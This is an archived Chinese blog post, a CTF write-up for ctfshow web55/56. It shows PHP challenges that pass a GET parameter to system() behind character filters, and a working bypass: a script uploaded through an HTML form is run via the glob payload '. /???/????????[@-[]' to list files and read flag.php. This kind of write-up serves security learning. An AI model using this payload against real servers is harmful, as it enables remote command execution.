---
title: 无字母数字rce（ctfshow web55）
author: Dre4m
blog_name: Dre4m
blog_url: https://dre4m017.github.io/
source_url: https://dre4m017.github.io/post/web55-no-letters-pure-numbers-rce-2npubc.html
published_at: '2025-09-05'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- web
- CTF
- 刷题日记
summary: 刷题过程中发现一个比较有意思但不知道的一种手法
license: 版权归原作者所有
content_hash: sha256:bb3fe4cf475d97f73246524c25c5a69ce05a0f9967ec9c87799e47fea5cd711b
---

> **原文标题**：无字母数字rce（ctfshow web55）
> **作者 / 博客**：Dre4m（[Dre4m](https://dre4m017.github.io/)）
> **原文链接**：<https://dre4m017.github.io/post/web55-no-letters-pure-numbers-rce-2npubc.html>
> **发布日期**：2025-09-05 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# web55-56（无字母数字rce）

# web55

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: Lazzaro
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-07 20:03:51
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

// 你们在炫技吗？
if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|[a-z]|\`|\%|\x09|\x26|\>|\</i", $c)){
        system($c);
    }
}else{
    highlight_file(__FILE__);
}
```

# web56

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: Lazzaro
# @Date:   2020-09-05 20:49:30
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-07 22:02:47
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

// 你们在炫技吗？
if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|[a-z]|[0-9]|\\$|\(|\{|\'|\"|\`|\%|\x09|\x26|\>|\</i", $c)){
        system($c);
    }
}else{
    highlight_file(__FILE__);
}
```

参考P神的文章 [无字母数字webshell之提高篇 | 离别歌](https://www.leavesongs.com/PENETRATION/webshell-without-alphanum-advanced.html)

一言以蔽之：

我们可以发送一个上传文件的POST包，此时PHP会将我们上传的文件保存在临时文件夹下，默认的文件名是`/tmp/phpXXXXXX`​，文件名最后6个字符是随机的大小写字母，利用`.`​来执行

执行`. /tmp/phpXXXXXX`​，也是有字母的。此时就可以用到Linux下的glob通配符：

- ​`*`​可以代替0个及以上任意字符
- ​`?`​可以代表1个任意字符

那么，`/tmp/phpXXXXXX`​就可以表示为`/*/?????????`​或`/???/?????????`​

但是符合`/???/?????????`​条件的文件有很多，最后发现所有文件名都是小写，只有PHP生成的临时文件包含大写字母。那么答案就呼之欲出了，我们只要找到一个可以表示“大写字母”的glob通配符，就能精准找到我们要执行的文件。

翻开ascii码表，可见大写字母位于`@`​与`[`​之间：

![image](./images/01.webp)

那么，我们可以利用`[@-[]`​来表示大写字母

当然，php生成临时文件名是**随机**的，最后一个字符**不一定是大写字母**，不过**多尝试几次**也就行了。

#

首先构造post上传文件的数据包

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>POST数据包POC</title>
</head>
<body>
<form action="http://09ad0846-4592-491f-99e1-9236d69b88a5.challenge.ctf.show/" method="post" enctype="multipart/form-data">
<!--链接是当前打开的题目链接-->
    <label for="file">文件名：</label>
    <input type="file" name="file" id="file"><br>
    <input type="submit" name="submit" value="提交">
</form>
</body>
</html>
```

然后bp抓包

![image](./images/02.webp)

​`?c=.%20/???/????????[@-[]`​

```
#!/bin/sh

ls
```

![image](./images/03.webp)

```
#!/bin/sh

cat flag.php
```

![image](./images/04.webp)

‍
